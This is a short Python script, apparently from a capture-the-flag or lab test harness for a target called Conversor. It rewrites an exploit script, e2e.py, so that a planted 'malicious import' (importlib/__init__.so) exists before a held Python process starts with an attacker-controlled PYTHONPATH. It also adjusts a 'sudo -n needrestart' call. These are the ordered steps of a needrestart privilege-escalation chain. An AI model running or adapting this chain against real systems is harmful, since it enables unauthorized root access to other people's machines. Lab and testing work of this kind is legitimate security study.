#!/usr/bin/env python3
"""Prepare the Conversor E2E payload in the same order as the upstream exploit."""
from pathlib import Path

path = Path(__file__).with_name("e2e.py")
source = path.read_text(encoding="utf-8")

launch = '''setsid nohup env PYTHONPATH="$dir" /usr/bin/python3 "$dir/hold.py" >"$dir/hold.log" 2>&1 </dev/null &
echo $! > "$dir/hold.pid"
sleep 2
kill -0 "$(cat "$dir/hold.pid")"'''
anchor = 'test -s "$dir/importlib/__init__.so"'

if source.count(launch) != 1 or source.count(anchor) != 1:
    raise SystemExit("Unexpected Conversor E2E setup; refusing an ambiguous rewrite")

source = source.replace(launch, "", 1)
source = source.replace("sudo -n /usr/sbin/needrestart -vv", "sudo -n /usr/sbin/needrestart -v -n")
source = source.replace(
    anchor,
    anchor + "\n# The malicious import must exist before Python starts.\n" + launch,
    1,
)
path.write_text(source, encoding="utf-8")
print("PASS: prepared the PYTHONPATH payload before starting the long-lived interpreter")
